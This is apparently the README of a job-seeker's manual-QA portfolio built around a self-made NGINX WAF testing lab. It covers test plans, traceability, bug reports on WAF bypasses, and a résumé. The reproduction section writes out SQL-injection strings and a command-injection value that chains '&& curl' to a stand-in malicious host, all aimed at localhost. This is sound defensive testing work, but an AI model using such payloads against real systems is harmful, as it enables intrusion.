# Manual QA Portfolio — Tal Apelfeld

A complete manual-QA bundle produced against my own **NGINX Security Lab** project: requirements, test cases, a bidirectional traceability matrix, formal bug reports for documented WAF bypasses (with CVSS v3.1 scoring), an IEEE 829-style test plan, and a test summary report.

Every claim in any document here is backed by a `REQ-NNN`, `TC-NNN`, or `BUG-NNN` link to its source — the bundle is self-contained and auditable.

> **System under test:** **NGINX Security Lab** — a self-contained WAF testing lab (vulnerable Node.js target + NGINX regex-based WAF + Python attack generator + log analyzer, all in Docker Compose). The lab and this QA bundle were built solo. *(Lab source repository will be published shortly; happy to share access privately on request.)*

## About me

Hi, I'm **Tal Apelfeld** — B.Sc. Computer Science student at **Holon Institute of Technology (HIT)** in my final year (expected graduation October 2026), looking for a **junior manual QA role**.

This portfolio exists because most "junior QA portfolios" test someone else's app. Mine tests a system **I built** — which means I had to do the part recruiters actually care about: read code I might be biased about, *attack my own design*, and report the defects honestly with CVSS scoring and suggested fixes, not just say "looks good to me."

### Why this portfolio is worth looking at

- **It's a real system, not a fictional one.** Every test case here runs against working containers you can stand up locally with `make start`. Every `curl` command in `test-cases.md` is executable.
- **The defects are real defects.** The 4 bug reports document genuine WAF bypasses found while testing — including `1' AND '1'='1` (SQLi conjunction-only form, no `OR`/`UNION`/comment markers) and `localhost && curl ...` (the `&&` operator isn't in the command-injection regex at all).
- **The block-rate numbers match the published baseline.** SQLi 90%, XSS 100%, Path Traversal 100%, Cmd Injection 67%, overall 89.2% — measured, not estimated.
- **The artifacts cross-reference each other.** REQ-007 traces to TC-005, TC-009 (Fail), and BUG-001; you can walk any requirement to its tests to its defects in one hop.

### QA-shaped experience I'm bringing in

- **SAP End-User Trainer & Go-Live Support — Sheba Medical Center (2025 – April 2026).** Hypercare-phase support during one of Israel's largest healthcare SAP rollouts (Tafnit → SAP). Reproduced end-user issues against the live system, triaged under time pressure, communicated repros to developers so issues got fixed before the next clinical shift.
- **Synclable (2023–2024).** Full-stack developer on a recycling-rewards platform (React + Node.js + MongoDB); ran functional and integration testing across the lifecycle, reducing regression bugs before release.
- **Smart Crosswalk (Nov 2025 – Jun 2026).** 3-person HIT industry-partnered project, real pilot with Holon Municipality at two intersections. Integration-tested the cross-layer event flow (camera → Python YOLOv8 detection → Node.js backend → Socket.IO broadcast → React UI → LoRaWAN LED) end-to-end.

## Recommended reading order

For a recruiter or hiring reviewer skimming, read top-to-bottom:

1. **[`test-plan.md`](test-plan.md)** — IEEE 829-style test plan: scope, approach, pass/fail criteria, risk, schedule.
2. **[`requirements.md`](requirements.md)** — 16 testable requirements (`REQ-001`..`REQ-016`) synthesized from the project README, NGINX config, and Compose topology. Excel-friendly: **[`requirements.csv`](requirements.csv)**.
3. **[`test-cases.md`](test-cases.md)** — 32 detailed test cases (`TC-001`..`TC-032`) with curl-runnable steps, expected/actual results, and defect links. Excel-friendly: **[`test-cases.csv`](test-cases.csv)**.
4. **[`rtm.md`](rtm.md)** — the Requirements Traceability Matrix in GitHub-rendered Markdown. Canonical version: **[`rtm.csv`](rtm.csv)** (opens in Excel / Google Sheets).
5. **[`bug-reports/`](bug-reports/)** — 4 formal bug reports for the documented WAF bypasses, with CVSS v3.1 vectors, CWE mapping, and suggested fixes. Excel-friendly summary: **[`bug-reports.csv`](bug-reports.csv)**.
6. **[`test-summary-report.md`](test-summary-report.md)** — IEEE 829-style TSR: results, defects summary, recommendations.
7. **[`payload-taxonomy.md`](payload-taxonomy.md)** *(bonus)* — adversarial classification of every payload in the attack generator, mapped to the specific WAF regex it targets.
8. **[`evidence/`](evidence/)** — raw block-rate baseline and evidence artifacts.
9. **[`templates/`](templates/)** — reusable test-case and bug-report templates I can carry into a new role.

## Cross-reference scheme

| Prefix | Meaning | File |
|---|---|---|
| `REQ-NNN` | Requirement | `requirements.md` |
| `TC-NNN` | Test case | `test-cases.md` |
| `BUG-NNN` | Defect | `bug-reports/BUG-NNN-*.md` |

IDs are stable. New entries append; deprecated entries are marked but never renumbered. Markdown anchor links follow the pattern `[REQ-001](requirements.md#req-001)` etc.

## Headline results

- **32 test cases executed** — 28 Pass, 4 Fail, 0 Blocked, 0 Not Run.
- **16 requirements, 100% coverage** — every requirement has ≥ 1 linked test case.
- **4 defects open**, all corresponding to the WAF gaps already documented in the project README's "Known WAF Gaps" section. CVSS range 7.5 – 9.6.
- **Overall block rate against the attack corpus: 89.2%** (SQLi 90%, XSS 100%, Path Traversal 100%, Cmd Injection 67%) — matches the lab's published baseline.

## How to reproduce

Every test case in this bundle is reproducible against the lab. Clone the lab repo, then:

```bash
make start                  # bring up the 3-container stack
# wait for `docker ps` to show all 3 services as (healthy)

# Execute a representative subset:
curl -i "http://localhost:8080/search?q=alice"                        # TC-002
curl -i "http://localhost:8080/search?q=%27%20OR%20%271%27%3D%271"    # TC-005
curl -i "http://localhost:8080/search?q=1%27%20AND%20%271%27%3D%271"  # TC-009 — BUG-001 reproducer
curl -i "http://localhost:8080/ping?host=localhost%20%26%26%20curl%20http%3A%2F%2Fmalicious.com"  # TC-023 — BUG-004 reproducer

make attack                 # run the full corpus (37 attack + 4 legit payloads)
make analyze                # print per-category block rates
make clean                  # tear down
```

## Skills demonstrated in this portfolio

- **Test design techniques:** equivalence partitioning, boundary value analysis, decision tables, error guessing, attack/adversarial test design
- **Test types:** functional, negative, regression, smoke, exploratory, security (OWASP Top 10), HTTP-level API
- **Test documentation:** IEEE 829 test plan, IEEE 829 test summary report, requirements catalog, test cases, bug reports, requirements traceability matrix (RTM)
- **Defect engineering:** CVSS v3.1 scoring, CWE mapping, severity vs. priority, suggested fix with code references
- **Tools I work in:** curl / HTTP, Docker Compose, Postman, Chrome DevTools, Git/GitHub, JIRA, VS Code
- **Methodologies:** STLC, SDLC, risk-based testing, traceability-first documentation
- **Adjacent automation:** Python `requests`-based attack runner, regex-based log parser (built as part of the lab; demonstrates I can move into automation later)

## Education & certifications

- **B.Sc. Computer Science** — Holon Institute of Technology (HIT). Expected graduation October 2026.
- **CompTIA Security+ (SY0-701)** — certified. Background in the OWASP Top 10 directly informs the security-leaning test cases and defect analysis in this portfolio.
- **Military service:** Fighter Commander, Paratroopers Brigade (2017–2019), led a 15-soldier team. Translates to pressure tolerance, ownership of outcomes, and clear written communication under stress.
- **Languages:** Hebrew (native), English (fluent), Russian (fluent).

## Contact

- **Email:** talapelfeld@gmail.com
- **Phone:** +972-50-471-8882
- **LinkedIn:** [linkedin.com/in/tal-apelfeld](https://www.linkedin.com/in/tal-apelfeld/)
- **GitHub:** [github.com/TalApelfeld](https://github.com/TalApelfeld)
- **Location:** Nes Ziona, Israel — open to Central District / Tel Aviv, hybrid or remote

## Bundle layout

```
qa-portfolio/
├── README.md                 # this file
├── test-plan.md              # IEEE 829 test plan
├── requirements.md           # REQ-001 .. REQ-016
├── requirements.csv          # same data, Excel-friendly
├── test-cases.md             # TC-001 .. TC-032
├── test-cases.csv            # same data, Excel-friendly
├── rtm.csv                   # canonical RTM (Excel)
├── rtm.md                    # RTM (GitHub-rendered)
├── test-summary-report.md    # IEEE 829 TSR
├── payload-taxonomy.md       # bonus adversarial-thinking artifact
├── bug-reports.csv           # defect summary, Excel-friendly
├── bug-reports/
│   ├── BUG-001-sqli-and-conjunction-bypass.md
│   ├── BUG-002-cmdi-semicolon-ls-la-bypass.md
│   ├── BUG-003-cmdi-semicolon-whoami-bypass.md
│   └── BUG-004-cmdi-double-ampersand-bypass.md
├── evidence/
│   └── block-rate-baseline.txt
└── templates/                # generic templates for use in new roles
    ├── test-case-template.md
    └── bug-report-template.md
```
